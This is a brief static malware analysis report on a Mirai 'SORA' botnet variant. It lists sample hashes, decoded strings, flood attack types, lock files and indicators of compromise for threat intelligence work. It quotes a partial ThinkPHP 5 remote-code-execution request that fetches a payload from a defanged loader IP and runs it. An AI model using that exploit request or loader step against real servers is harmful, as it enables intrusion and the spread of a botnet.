# 45 — Mirai "SORA" (phantom) with ThinkPHP scanner

Static analysis only (2026-12-19): no sample was executed and no server was contacted.

## Samples

| File | Size | SHA-256 |
|---|---:|---|
| `855ff47e9c1256e2_telnet_phantom.arm` | 106360 B | `855ff47e9c1256e252d2d6a313cd4d4ee2a6ce3339309f8e14986c92ae169cd3` |
| `4c84dc529d9462ae_telnet_phantom.arm7` | 106272 B | `4c84dc529d9462ae25be0140346a777725aa0b1d0f29c4cb4903878048ac8ef5` |

## How it works

Two builds (ARM and ARMv7) of the same code, not stripped, with Mirai symbols (`table_*`, `killer_*`, `scanner_init`, `resolve_cnc_addr`, `watchdog_maintain`). The table is decoded with XOR `0x54`: it contains `/bin/busybox SORA`, `SORA: applet not found`, `TSource Engine Query`, `/dev/watchdog`, `Connected To CNC`.

- Attacks: `tcpsyn`, `tcpack`, `tcpstomp`, `tcpxmas`, `udpplain`, `udpgeneric`, `udpdns`, `udpvse`, `udphz`, `std`, `greip`, `greeth`.
- `thinkphp_scanner` scanner: request `/index.php?s=/index/\think\app/invokefunction&function=call_user_func_array&vars[0]=shell_exec…` that downloads `wget` from `64[.]118[.]145[.]54` to `/tmp/.p` and runs it (remote code execution in ThinkPHP 5).
- Instance lock `/tmp/.phantom.lock` and `/data/local/tmp/.phantom.lock` (Android as well).

## IOC

- Loader `64[.]118[.]145[.]54` (path `/wget`); files `/tmp/.phantom.lock`, `/tmp/.p`.

## Limitations

The C2 domain/address is read from the table (`resolv_lookup` with `inet_addr` fallback) and **was not recovered**.
